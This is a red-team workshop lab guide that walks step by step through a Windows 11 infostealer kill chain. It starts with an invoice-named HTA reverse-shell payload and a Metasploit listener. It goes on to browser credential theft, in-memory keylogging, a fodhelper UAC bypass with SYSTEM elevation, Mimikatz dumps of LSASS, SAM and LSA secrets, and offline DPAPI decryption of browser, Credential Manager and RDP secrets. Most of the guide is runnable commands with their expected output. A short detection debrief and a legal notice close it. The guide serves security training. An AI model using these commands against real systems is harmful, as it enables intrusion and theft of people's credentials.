<p align="center">
  <img src="assets/red-team-village.png" alt="Red Team Village" width="160">
</p>

# DPAPI Is Not a Boundary

### A Full Infostealer Kill Chain Operators Can Replicate

**Workshop Lab Guide — Red Team Village**

**Filipi Pires**
Head of Technical Advocacy at [SCYTHE](https://scythe.io) and Founder and CEO — [CROSS-INTEL](https://cross-intel.com)

*All open-source tooling · No zero-days · No commercial C2*

[← Back to README](README.md)

---

## Workshop Overview

This guide walks through a complete infostealer kill chain executed against Windows 11 21H2 running default UAC. Every command is meant to be run live. Copy each block, run it in order, and confirm the expected result before moving on.

### Lab Topology

- **Attacker: Kali Linux — 172.16.146.203** *(You need to change for your IP Address lab)*
- **Target: Windows 11 21H2 (Build 22000), WINDEV2204EVAL — 172.16.146.243** *(You need to change for your IP Address lab)*
- Network: isolated /24 segment, no internet egress
- Tooling: Metasploit, msfvenom, Kiwi (Mimikatz), impacket, Python3

> **Environment note**
> IP addresses in this guide match the reference lab. If your assigned VMs use different addresses, substitute your own attacker and target IPs wherever `172.16.146.203` (Kali) or `172.16.146.243` (Windows) appear.

### Stages

- **Stage 1** — HTA delivery and Meterpreter session
- **Stage 2** — Browser credential extraction (Chrome / Edge, DPAPI loot)
- **Stage 3** — Keylogging inside explorer.exe memory
- **Stage 4** — UAC bypass via fodhelper, SYSTEM via Named Pipe Impersonation
- **Stage 5** — Kiwi / LSASS / SAM / LSA secrets, DPAPI_SYSTEM, the close-loop
- **Bonus** — Credential Manager, RDP / TERMSRV, WiFi profiles
- **Detection debrief** — what fires on default Windows 11, and what does not

---

## Stage 1 — HTA Delivery and Meterpreter Session

**Goal:** generate a malicious HTA payload, serve it over HTTP, and catch a Meterpreter session when the victim executes it.

### 1.1  Generate the HTA payload (Kali)

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=172.16.146.203 LPORT=4444 -f hta-psh \
  -o Invoice_2026.hta
```

> **Expected result**
> Final size of hta-psh file: ~7900 bytes. Saved as `Invoice_2026.hta`.

### 1.2  Serve the payload over HTTP (Kali)

```bash
python3 -m http.server 8080
```

> **Expected result**
> `Serving HTTP on 0.0.0.0 port 8080 ...`

### 1.3  Start the listener (Kali, new terminal)

```bash
msfconsole -q -x "use exploit/multi/handler; \
set payload windows/x64/meterpreter/reverse_tcp; \
set LHOST 172.16.146.203; \
set LPORT 4444; \
run"
```

> **Expected result**
> `Started reverse TCP handler on 172.16.146.203:4444`

### 1.4  Download and execute on the target (Windows)

In the Windows VM browser, download the payload, then execute it:

```powershell
# Browser: http://172.16.146.203:8080/Invoice_2026.hta
# Then double-click the file, or run from PowerShell:
mshta.exe "C:\Users\User\Downloads\Invoice_2026.hta"
```

> **Expected result**
> Meterpreter session 1 opened (`172.16.146.203:4444 -> 172.16.146.243`).
> Confirm context with `sysinfo` and `getuid` → `WINDEV2204EVAL\User`

> **Why HTA**
> HTA runs through the Windows Script Host and is treated as a trusted local application, bypassing browser download controls. The invoice filename increases the odds of execution in a real phishing scenario.

---

## Stage 2 — Browser Credential Extraction

**Goal:** collect Chrome and Edge credentials, cookies, and history. The Login Data is DPAPI-encrypted at rest; we capture the encrypted loot now and decrypt it in Stage 5.

### 2.1  Extract browser data (Meterpreter)

```
run post/windows/gather/enum_browsers
```

> **Expected result**
> Cookies, Login Data, and History downloaded to `/root/.msf4/loot/`. Edge and Chrome versions enumerated, extension JSON files extracted.

### 2.2  Confirm the loot (Kali)

```bash
ls /root/.msf4/loot/
```

> **Expected result**
> Files named `..._chromeCookies_*.bin`, `..._chromeLoginData_*.bin`, `..._chromeHistory_*.bin`

> **Hold this thought**
> The Login Data blob is unreadable right now — it is DPAPI-encrypted and tied to the user context. Keep it. In Stage 5 we recover the key that unlocks it. That is the close-loop.

---

## Stage 3 — Keylogging in explorer.exe Memory

**Goal:** migrate into explorer.exe and capture keystrokes in memory, with zero disk writes.

### 3.1  Migrate and start the keyscan (Meterpreter)

```
migrate -N explorer.exe
keyscan_start
```

> **Expected result**
> `Migration completed successfully. Starting the keystroke sniffer ...`

### 3.2  Dump captured keystrokes (Meterpreter)

After typing occurs on the target, dump the buffer:

```
keyscan_dump
keyscan_stop
```

> **Expected result**
> Captured keystrokes printed to console, e.g. username and password typed into any window.

> **Why it evades file AV**
> The hook runs inside the explorer.exe address space and intercepts Windows keyboard messages in memory. Nothing is written to disk, so signature-based antivirus has nothing to scan.

---

## Stage 4 — UAC Bypass and SYSTEM

**Goal:** bypass default UAC using fodhelper, then elevate to SYSTEM via Named Pipe Impersonation.

### 4.1  Enumerate local exploits (Meterpreter)

```
run post/multi/recon/local_exploit_suggester
```

> **Expected result**
> Multiple viable vectors listed, including `exploit/windows/local/bypassuac_fodhelper`.

### 4.2  Run the fodhelper bypass (Meterpreter → msf)

```
background
use exploit/windows/local/bypassuac_fodhelper
set SESSION 1
set LHOST 172.16.146.203
set LPORT 5555
run
```

> **Expected result**
> `UAC is set to Default. BypassUAC can bypass this setting.` Meterpreter session 2 opened.

### 4.3  Elevate to SYSTEM (Meterpreter, session 2)

```
sessions -i 2
getsystem
getuid
```

> **Expected result**
> `...got system via technique 1 (Named Pipe Impersonation).` Server username: `NT AUTHORITY\SYSTEM`

> **UAC Default is not a boundary**
> fodhelper.exe auto-elevates without a prompt. The attacker writes the payload path to the `ms-settings\shell\open\command` registry key and the execution hijack runs at high integrity. No user interaction required.

---

## Stage 5 — LSASS, DPAPI_SYSTEM, and the Close-Loop

**Goal:** dump credentials from LSASS and SAM, recover the DPAPI_SYSTEM master key from LSA secrets, then use it to decrypt the browser loot collected in Stage 2.

### 5.1  Load Kiwi and dump credentials (Meterpreter, SYSTEM)

```
load kiwi
creds_all
lsa_dump_sam
lsa_dump_secrets
```

> **Expected result**
> SAM dump returns NTLM hashes for local accounts. `lsa_dump_secrets` returns DefaultPassword, DPAPI_SYSTEM (the master key), and NL$KM.

> **⚠️ Architecture gotcha**
> `sekurlsa::` commands read raw LSASS memory and require an x64-native, SYSTEM-level process. If Kiwi loads as x86, migrate into a native x64 SYSTEM process (for example `winlogon.exe`) after `getsystem`, then reload kiwi.

### 5.2  Extract cached DPAPI master keys (Meterpreter)

```
kiwi_cmd sekurlsa::dpapi
```

> **Expected result**
> One or more master keys printed in cleartext, each with a GUID and MasterKey value.

### 5.3  Decrypt the browser loot — the close-loop (Kali)

Match the master key GUID to the browser Login Data blob, then decrypt it offline. This closes the loop: the key recovered in Stage 5 unlocks the loot from Stage 2.

```bash
# Inspect the blob to find the required master key GUID:
impacket-dpapi credential -file <chrome_login_data_blob>

# Decrypt using the matching master key from sekurlsa::dpapi:
impacket-dpapi credential -file <chrome_login_data_blob> -key 0x<masterkey_hex>
```

> **Expected result**
> Username and password fields returned in cleartext.

> **The close-loop**
> No second exploit. No new access. A single user-context session produced both the encrypted loot and the key that unlocks it. This is the concrete credential pivot operators can build an engagement around.

---

## Bonus — Beyond the Browser

The same DPAPI_SYSTEM key decrypts every DPAPI-protected store on the host, not just the browser. These stages demonstrate the broader blast radius.

### B.1  Seed the target stores (Windows, run once before attacking)

These commands create realistic credentials to recover later. In a real engagement these already exist on the victim.

```cmd
:: Credential Manager (generic / domain entry):
cmdkey /add:fileserver01.corp.local /user:CORP\jsmith /pass:Summer2026!

:: RDP / TERMSRV entry:
cmdkey /generic:TERMSRV/172.16.146.250 /user:CORP\jsmith /pass:Summer2026!

:: Confirm both are stored:
cmdkey /list
```

> **Expected result**
> Two entries: `Domain:target=fileserver01.corp.local` and `LegacyGeneric:target=TERMSRV/172.16.146.250`

> **Methodology note**
> The RDP credential is seeded via `cmdkey /generic` rather than a live `mstsc.exe` handshake, because Windows 11 client editions only allow a single interactive console session when the attacker and target share the same host. The resulting Credential Manager artifact is API-identical to one created by a real RDP "Remember me" flow — both paths write through `CredWrite`. Provenance differs; the resulting DPAPI blob does not.

### B.2  Locate and download the credential blobs (Meterpreter, SYSTEM)

```
ls C:\\Users\\User\\AppData\\Roaming\\Microsoft\\Credentials\\
download C:\\Users\\User\\AppData\\Roaming\\Microsoft\\Credentials\\<blob> /root/
```

> **Expected result**
> Blob files downloaded to Kali for offline decryption.

### B.3  Decrypt Credential Manager and RDP blobs (Kali)

```bash
impacket-dpapi credential -file /root/<blob> -key 0x<masterkey_hex>
```

> **Expected result**
> Credential Manager blob: Username `CORP\jsmith`, password `Summer2026!`
> RDP / TERMSRV blob: same credential, different store.

### B.4  WiFi profiles — the contrast (Windows)

Not every Windows credential store uses DPAPI. Saved WiFi passphrases can sit in plaintext XML on disk.

```powershell
netsh wlan show profile name="<SSID>" key=clear
# or inspect the profile XML directly:
Get-Content "$env:ProgramData\Microsoft\Wlansvc\Profiles\...xml"
```

> **Expected result**
> `keyMaterial` field shows the passphrase in cleartext when `<protected>` is false — no DPAPI, no decryption needed.

---

## Detection Debrief

What a defender running default Windows 11 would — and would not — see. This is a conceptual visibility map, not a live capture. Default Windows 11 ships without Sysmon, so most of these signals require tooling that many organizations have not deployed.

| Stage | Signal | The gap |
|---|---|---|
| HTA delivery | `EID 1: mshta.exe spawns powershell.exe` | Fires only if Sysmon is deployed |
| C2 session | `EID 3: outbound to non-standard port` | Egress often unmonitored |
| Keylogging | `In-memory inside explorer.exe` | No disk write, no clear event |
| UAC bypass | `EID 13: registry write to ms-settings` | Rarely alerted by default |
| LSASS dump | `EID 10: process access to lsass.exe` | Needs an EDR behavioral rule |

### What actually matters

- **In-memory beats file AV** — Meterpreter never touches disk.
- **UAC Default is not a boundary** — fodhelper elevates silently.
- **LSASS is the crown jewel** — one dump breaks every DPAPI store.
- **Detection needs behavior, not signatures** — EID 10 process-access plus PowerShell Script Block logging.

> **Closing thought**
> The kill chain is replayable end to end with open-source tooling. The real question for defenders is whether anything is watching the steps that leave a signal.

---

## Legal & Ethical Notice

**This material is published for study and research purposes only.**

It is provided exclusively for educational study, security research, authorized security training, and red team engagements conducted with explicit written permission from the system owner.

It is not intended for and must not be used in any unauthorized activity. Executing these techniques against systems you do not own or lack authorization to test is illegal and may constitute a criminal offense in most jurisdictions. Run everything in an isolated lab environment.

The author, [SCYTHE](https://scythe.io), and [CROSS-INTEL](https://cross-intel.com) assume no liability for misuse. Responsibility for any use of this material rests entirely with the person performing it.

Released under the [MIT License](LICENSE).
